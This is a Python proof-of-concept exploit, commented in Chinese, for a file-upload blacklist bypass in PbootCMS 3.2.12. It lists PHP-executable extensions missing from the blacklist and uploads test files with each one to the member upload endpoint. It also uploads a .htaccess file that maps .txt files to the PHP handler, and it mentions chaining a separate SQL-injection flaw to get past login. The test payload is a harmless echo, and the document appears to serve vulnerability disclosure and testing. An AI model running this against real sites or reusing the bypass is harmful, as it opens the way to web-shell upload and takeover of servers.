"""
PbootCMS 3.2.12 - 文件上传黑名单绕过 PoC
VULN-04: File Upload Blacklist Bypass

用法:
    python poc_upload_bypass.py --url http://localhost/PbootCMS-3.2.12

前提:
    - 需要有效的前台会员登录凭据 (或使用VULN-01的SQLi绕过)
    - 会员登录后可使用 /member/upload 接口
    - 服务器需配置了对 .pht/.phar 等扩展名的PHP解析
"""

import argparse
import requests
import sys
import io


def banner():
    print("=" * 60)
    print(" PbootCMS 3.2.12 Upload Bypass PoC")
    print(" VULN-04 | CVSSv3: 8.1 | HIGH")
    print("=" * 60)


# 当前黑名单（来自 core/function/file.php 第282-298行）
CURRENT_BLACKLIST = [
    "php", "jsp", "asp", "vb", "exe", "sh", "cmd",
    "bat", "vbs", "phtml", "class",
    "php2", "php3", "php4", "php5",
]

# 可能绕过的扩展名
BYPASS_EXTENSIONS = [
    ("pht", "Apache 默认可解析为PHP"),
    ("phar", "PHP Archive, 可作为PHP执行"),
    ("php7", "PHP 7.x 替代扩展名"),
    ("phps", "PHP源码文件, 部分配置可执行"),
    ("shtml", "SSI 服务器端包含"),
    ("cgi", "CGI 脚本"),
    ("htaccess", "Apache 配置覆盖文件"),
    ("user.ini", "PHP 配置覆盖文件"),
]


def check_blacklist():
    """静态分析: 检查黑名单遗漏"""
    print("\n[*] 静态分析: 文件上传扩展名黑名单")
    print("-" * 50)
    print(f"[*] 当前黑名单 ({len(CURRENT_BLACKLIST)} 项):")
    print(f"    {', '.join(CURRENT_BLACKLIST)}")

    print(f"\n[!] 遗漏的危险扩展名:")
    for ext, desc in BYPASS_EXTENSIONS:
        in_blacklist = ext in CURRENT_BLACKLIST
        status = "已拦截" if in_blacklist else "可绕过"
        icon = "[-]" if in_blacklist else "[!!!]"
        print(f"    {icon} .{ext:12s} - {status} - {desc}")


def test_upload_bypass(base_url, session, cookie=None):
    """动态测试: 尝试上传绕过黑名单的文件"""
    upload_url = base_url.rstrip("/") + "/member/upload"

    print(f"\n[*] 动态测试: 上传接口 {upload_url}")
    print("-" * 50)

    if cookie:
        session.headers["Cookie"] = cookie

    # 用于检测的无害PHP内容（不执行任何操作）
    test_content = b"<?php echo 'PBOOTCMS_UPLOAD_TEST'; ?>"

    results = []
    for ext, desc in BYPASS_EXTENSIONS:
        filename = f"test_poc.{ext}"
        print(f"\n[*] 尝试上传: {filename}")

        files = {
            "upload": (filename, io.BytesIO(test_content), "application/octet-stream")
        }

        try:
            resp = session.post(upload_url, files=files, timeout=10)
            print(f"    HTTP: {resp.status_code}")

            try:
                json_resp = resp.json()
                code = json_resp.get("code", -1)
                data = json_resp.get("data", "")

                if code == 1:
                    print(f"    [!!!] 上传成功! 路径: {data}")
                    results.append((ext, data, "SUCCESS"))
                else:
                    msg = json_resp.get("data", "未知")
                    print(f"    [-] 上传被拒: {msg}")
                    results.append((ext, msg, "BLOCKED"))
            except ValueError:
                snippet = resp.text[:200]
                print(f"    [?] 非JSON响应: {snippet}")
                results.append((ext, snippet, "UNKNOWN"))

        except requests.exceptions.RequestException as e:
            print(f"    [!] 请求异常: {e}")
            results.append((ext, str(e), "ERROR"))

    # 汇总
    print("\n" + "=" * 60)
    print(" 上传测试结果汇总")
    print("=" * 60)
    print(f"{'扩展名':12s} {'状态':10s} {'详情'}")
    print("-" * 60)
    for ext, detail, status in results:
        icon = "[!!!]" if status == "SUCCESS" else "[-]"
        print(f"{icon} .{ext:10s} {status:10s} {str(detail)[:60]}")

    uploaded = [r for r in results if r[2] == "SUCCESS"]
    if uploaded:
        print(f"\n[VULNERABLE] {len(uploaded)} 个扩展名成功绕过黑名单!")
        print("建议: 改用白名单机制")
        return True
    else:
        print("\n[INFO] 未能通过上传接口绕过 (可能需要先登录)")
        return False


def test_htaccess_upload(base_url, session):
    """测试 .htaccess 上传（Apache特有）"""
    upload_url = base_url.rstrip("/") + "/member/upload"

    print(f"\n[*] 特殊测试: .htaccess 上传")
    print("-" * 50)

    htaccess_content = b"AddType application/x-httpd-php .txt\n"

    files = {
        "upload": (".htaccess", io.BytesIO(htaccess_content), "text/plain")
    }

    try:
        resp = session.post(upload_url, files=files, timeout=10)
        try:
            json_resp = resp.json()
            if json_resp.get("code") == 1:
                print(f"[!!!] .htaccess 上传成功! 这极其危险!")
                print(f"      攻击者可改变任意文件的解析方式")
                return True
            else:
                print(f"[-] .htaccess 被拒绝: {json_resp.get('data', '')}")
        except ValueError:
            pass
    except Exception as e:
        print(f"[!] 异常: {e}")

    return False


def main():
    banner()

    parser = argparse.ArgumentParser(description="PbootCMS Upload Bypass PoC")
    parser.add_argument("--url", required=True, help="目标URL")
    parser.add_argument("--cookie", help="已登录的Cookie (如: PHPSESSID=xxx)")
    parser.add_argument("--static-only", action="store_true", help="仅做静态分析，不发送请求")
    args = parser.parse_args()

    # 静态分析（始终执行）
    check_blacklist()

    if args.static_only:
        print("\n[*] 静态分析完成 (未发送任何请求)")
        return

    # 动态测试
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    })

    test_upload_bypass(args.url, session, args.cookie)
    test_htaccess_upload(args.url, session)


if __name__ == "__main__":
    main()
